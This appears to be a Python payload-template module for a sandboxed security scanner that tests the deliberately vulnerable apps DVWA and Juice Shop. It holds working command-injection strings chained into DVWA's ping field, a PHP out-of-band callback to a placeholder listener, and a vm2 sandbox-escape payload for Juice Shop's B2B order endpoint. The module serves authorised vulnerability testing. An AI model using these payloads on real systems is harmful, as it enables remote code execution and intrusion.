"""Command-injection / RCE payload templates for DVWA and Juice Shop.

DVWA (primary target for this class -- OS command injection, CWE-78):
``POST /vulnerabilities/exec/`` shells out to the real ``ping`` binary via
the ``ip`` form field, with no sanitization at all at low security. Per
sandbox/dvwa/docker-compose.fragment.yml's ``ping_group_range`` comment,
unprivileged ``ping`` is made to work via the
``net.ipv4.ping_group_range: "0 2147483647"`` sysctl (NOT a capability --
an earlier draft of that fragment incorrectly reached for ``NET_RAW``,
which was corrected). ``dvwa_rce_baseline_ping_control`` below is exactly
the positive control that fragment's own comment calls for: confirm ping
itself still works, with NO injected content at all, before trusting any
of the actual injection templates' results -- a failed injection payload
is ambiguous between "not vulnerable" and "ping itself is broken" unless
this baseline is also known to pass.

Every injection template writes its canary to a file under
``/var/www/html/hackable/uploads`` -- the exact path the
``dvwa-uploads`` named volume is already mounted at (confirmed in
sandbox/dvwa/docker-compose.fragment.yml and sandbox/README.md Sec3),
reusing existing, documented, externally-readable infrastructure rather
than assuming a new mount. This also means every one of these templates'
``filesystem_write`` evidence is read back exactly the way
sandbox/README.md already describes for the upload_traversal class.

CONFIRMED CONSTRAINT: php:8-apache (DVWA's base image) does NOT ship curl
or wget (confirmed directly in sandbox/dvwa/docker-compose.fragment.yml's
own healthcheck comment: "does NOT ship curl or wget by default"). The
out-of-band-callback template below therefore uses ``php -r
"@file_get_contents(...)"`` instead -- the exact same mechanism that
fragment's own healthcheck already relies on, so it is known-present
rather than assumed.

OOB_LISTENER_HOST below is a documented placeholder, not a wired-up
service: ``internal: true`` sandbox networks have no route to the real
internet (sandbox/ISOLATION.md Sec3), so a genuine out-of-band callback
needs a listener container reachable on the *same* internal network as
the target -- analogous to how mitmproxy is already dual-homed onto it.
Whoever builds that listener (or decides to repoint this at mitmproxy's
own address, if its inbound-catch-all behavior supports it) should update
this one constant; a DNS-based exfil channel was deliberately NOT used
here, since ISOLATION.md's own egress-leak probe treats unexpected DNS
resolution from an internal network as a leak to flag, not a mechanism to
rely on.

Juice Shop has no classic OS-command-injection surface (CWE-78) at all --
confirmed from its own fragment: the published image is
``FROM gcr.io/distroless/nodejs24-debian13``, which has no shell at all,
so a `/bin/sh`-spawning call like ``child_process.exec``/``execSync``
would fail outright here (``ENOENT: spawn /bin/sh``), independent of any
application-level vulnerability. Juice Shop's actual, well-documented
"RCE"/"RCE DoS" challenges instead achieve arbitrary code execution via a
JS sandbox-escape (CWE-94, code injection) against the deprecated B2B
order endpoint's `vm2`/`safe-eval`-based expression evaluator, escalating
to the same end result (attacker-controlled execution inside the target
process) that OS command injection achieves by a different route. Both
templates below use pure Node built-in APIs reached via the escape
(``fs.writeFileSync``, ``http.get``) rather than ``child_process``, for
exactly the no-shell reason above.

HIGHEST-UNCERTAINTY TEMPLATES IN THIS LIBRARY: both Juice Shop templates.
The ``this.constructor.constructor('return process')()`` Function-
constructor sandbox-escape idiom is extremely well-documented across
public vm/vm2/safe-eval escape write-ups and CTF solutions, but (a) the
exact endpoint/field name (``POST /b2b/v2/orders``, ``orderLinesData``)
and (b) whether this exact escape gadget still works against whatever
vm2/safe-eval version the pinned v20.3.0 image ships (vm2 has patched
several sandbox-escape CVEs over time) were NOT independently
re-verified against a live container in this session. Confirm both at
Phase 1 bring-up before relying on these two templates; classify a clean
failure of both as "needs investigation", not as "Juice Shop has no RCE".
"""

from ._shared import (
    CANARY_PLACEHOLDER,
    PayloadTemplate,
    filesystem_write_contains_canary,
    http_response_pattern,
    out_of_band_callback_received,
)

_C = CANARY_PLACEHOLDER
_DVWA_UPLOADS_PATH = "/var/www/html/hackable/uploads"

# Documented placeholder -- see module docstring.
OOB_LISTENER_HOST = "sentinelgate-oob-listener"

PAYLOADS: list[PayloadTemplate] = [
    # ------------------------------------------------------------------
    # DVWA
    # ------------------------------------------------------------------
    PayloadTemplate(
        name="dvwa_rce_baseline_ping_control",
        vuln_class="rce",
        technique="baseline_control",
        http_method="POST",
        path_pattern="/vulnerabilities/exec/",
        applicable_targets=["dvwa"],
        form_fields_template={"ip": "127.0.0.1", "Submit": "Submit"},
        success_criteria=http_response_pattern(
            "NOT a vulnerability finding -- a coverage/environment "
            "sanity check that unprivileged ping (the ping_group_range "
            "sysctl fix documented in the DVWA fragment) actually works "
            "at all, with zero injected content. A failure here means "
            "every other RCE template's result against DVWA is "
            "ambiguous (vulnerable-but-broken-ping looks identical to "
            "not-vulnerable) and must not be trusted until this passes.",
            status_codes=(200,),
            body_substrings_any=("PING 127.0.0.1", "bytes from 127.0.0.1", "0% packet loss"),
        ),
        cwe="",
        description="Baseline control: confirm ping itself works before trusting any injection template below.",
        notes="Run this first, once per DVWA container lifetime/restart, before the semicolon/&&/pipe/backtick/OOB templates.",
    ),
    PayloadTemplate(
        name="dvwa_rce_semicolon_filewrite",
        vuln_class="rce",
        technique="command_chaining_semicolon",
        http_method="POST",
        path_pattern="/vulnerabilities/exec/",
        applicable_targets=["dvwa"],
        form_fields_template={
            "ip": "127.0.0.1; echo " + _C + " > " + _DVWA_UPLOADS_PATH + "/sg_" + _C + ".txt",
            "Submit": "Submit",
        },
        success_criteria=filesystem_write_contains_canary(
            "`;` unconditionally runs the second command regardless of "
            "ping's own exit status; the canary file lands in the "
            "already-mounted dvwa-uploads volume, externally readable "
            "without needing to exec into the container.",
            also=("canary_exfiltrated",),
        ),
        cwe="CWE-78",
        description="OS command injection via `;` command chaining.",
        notes="Also expect ping's own normal output still present in the HTTP response, confirming both commands ran.",
    ),
    PayloadTemplate(
        name="dvwa_rce_and_filewrite",
        vuln_class="rce",
        technique="command_chaining_and",
        http_method="POST",
        path_pattern="/vulnerabilities/exec/",
        applicable_targets=["dvwa"],
        form_fields_template={
            "ip": "127.0.0.1 && echo " + _C + " > " + _DVWA_UPLOADS_PATH + "/sg_" + _C + ".txt",
            "Submit": "Submit",
        },
        success_criteria=filesystem_write_contains_canary(
            "`&&` only runs the second command if ping succeeds, which "
            "it should given the baseline control above -- demonstrates "
            "a conditional chaining operator distinct from `;`.",
            also=("canary_exfiltrated",),
        ),
        cwe="CWE-78",
        description="OS command injection via `&&` command chaining.",
        notes="Depends on dvwa_rce_baseline_ping_control passing (ping must succeed for && to proceed).",
    ),
    PayloadTemplate(
        name="dvwa_rce_pipe_filewrite",
        vuln_class="rce",
        technique="command_chaining_pipe",
        http_method="POST",
        path_pattern="/vulnerabilities/exec/",
        applicable_targets=["dvwa"],
        form_fields_template={
            "ip": "127.0.0.1 | echo " + _C + " > " + _DVWA_UPLOADS_PATH + "/sg_" + _C + ".txt",
            "Submit": "Submit",
        },
        success_criteria=filesystem_write_contains_canary(
            "`|` pipes ping's stdout into echo; echo ignores stdin and "
            "still writes its own literal argument, so the file write "
            "side effect happens regardless of what ping produced -- "
            "demonstrates the pipe separator is accepted at all, not "
            "real data pipelining between the two commands.",
            also=("canary_exfiltrated",),
        ),
        cwe="CWE-78",
        description="OS command injection via `|` pipe chaining.",
        notes="The pipe is syntactic here, not semantic -- see success_criteria description.",
    ),
    PayloadTemplate(
        name="dvwa_rce_backtick_filewrite",
        vuln_class="rce",
        technique="command_substitution_backtick",
        http_method="POST",
        path_pattern="/vulnerabilities/exec/",
        applicable_targets=["dvwa"],
        form_fields_template={
            "ip": "127.0.0.1 `echo " + _C + " > " + _DVWA_UPLOADS_PATH + "/sg_" + _C + ".txt`",
            "Submit": "Submit",
        },
        success_criteria=filesystem_write_contains_canary(
            "Backtick command substitution runs the inner command and "
            "substitutes its (here, empty, since stdout was redirected "
            "to a file) output into ping's argument list -- the file "
            "write side effect happens regardless of how ping then "
            "handles the substituted (likely empty/whitespace) value.",
            also=("canary_exfiltrated",),
        ),
        cwe="CWE-78",
        description="OS command injection via backtick command substitution.",
        notes="ping may itself error on the resulting empty argument; that does not affect the file-write evidence.",
    ),
    PayloadTemplate(
        name="dvwa_rce_php_oob_callback",
        vuln_class="rce",
        technique="out_of_band_callback",
        http_method="POST",
        path_pattern="/vulnerabilities/exec/",
        applicable_targets=["dvwa"],
        form_fields_template={
            "ip": (
                "127.0.0.1; php -r \"@file_get_contents('http://"
                + OOB_LISTENER_HOST
                + "/sg/"
                + _C
                + "');\""
            ),
            "Submit": "Submit",
        },
        success_criteria=out_of_band_callback_received(
            "Uses `php -r` (confirmed present -- it's the exact "
            "mechanism the DVWA fragment's own healthcheck already "
            "relies on) to make an outbound HTTP request to a listener "
            "SentinelGate controls, timed to this specific payload, "
            "carrying the canary in the request path -- useful when "
            "there is no other visible output channel to confirm "
            "execution through.",
        ),
        cwe="CWE-78",
        description="OS command injection, out-of-band HTTP callback via the PHP CLI (no curl/wget needed).",
        notes=(
            "OOB_LISTENER_HOST is a documented placeholder -- see module "
            "docstring. curl/wget are deliberately NOT used: confirmed "
            "absent from this exact base image."
        ),
    ),
    # ------------------------------------------------------------------
    # Juice Shop
    # ------------------------------------------------------------------
    PayloadTemplate(
        name="juiceshop_rce_vm2_escape_filewrite",
        vuln_class="rce",
        technique="sandbox_escape_code_injection",
        http_method="POST",
        path_pattern="/b2b/v2/orders",
        applicable_targets=["juice-shop"],
        content_type="application/json",
        body_template=(
            "{\"orderLinesData\": \"this.constructor.constructor('return process')()"
            ".mainModule.require('fs').writeFileSync('/juice-shop/data/sg_"
            + _C
            + ".txt','"
            + _C
            + "')\"}"
        ),
        success_criteria=filesystem_write_contains_canary(
            "The Function-constructor sandbox-escape idiom reaches the "
            "real Node `process` global from inside the B2B endpoint's "
            "vm2/safe-eval expression evaluator, then uses "
            "`process.mainModule.require('fs')` (a standard way to reach "
            "`require` without it being directly in scope) to write the "
            "canary into the already-mounted, externally-readable "
            "juice-shop-data volume -- pure Node API, no shell spawn, "
            "since the distroless base image has no shell at all.",
            also=("canary_exfiltrated",),
        ),
        cwe="CWE-94",
        description="JS sandbox-escape code injection via the deprecated B2B order endpoint, escalating to arbitrary file write.",
        notes="Highest-uncertainty template in this library -- see module docstring's flagged-uncertainty section.",
    ),
    PayloadTemplate(
        name="juiceshop_rce_vm2_escape_oob_callback",
        vuln_class="rce",
        technique="sandbox_escape_code_injection",
        http_method="POST",
        path_pattern="/b2b/v2/orders",
        applicable_targets=["juice-shop"],
        content_type="application/json",
        body_template=(
            "{\"orderLinesData\": \"this.constructor.constructor('return process')()"
            ".mainModule.require('http').get('http://"
            + OOB_LISTENER_HOST
            + "/sg/"
            + _C
            + "')\"}"
        ),
        success_criteria=out_of_band_callback_received(
            "Same Function-constructor escape as the filewrite variant, "
            "this time reaching Node's built-in `http` module (pure "
            "JS/Node API, no shell spawn) to make an outbound callback "
            "to a listener SentinelGate controls -- a second, "
            "independent proof path for the same underlying escape, in "
            "case fs-level write access is ever more restricted than "
            "outbound HTTP in some future image variant.",
        ),
        cwe="CWE-94",
        description="JS sandbox-escape code injection via the B2B order endpoint, escalating to an out-of-band HTTP callback.",
        notes="OOB_LISTENER_HOST is the same documented placeholder as the DVWA OOB template -- see module docstring.",
    ),
]
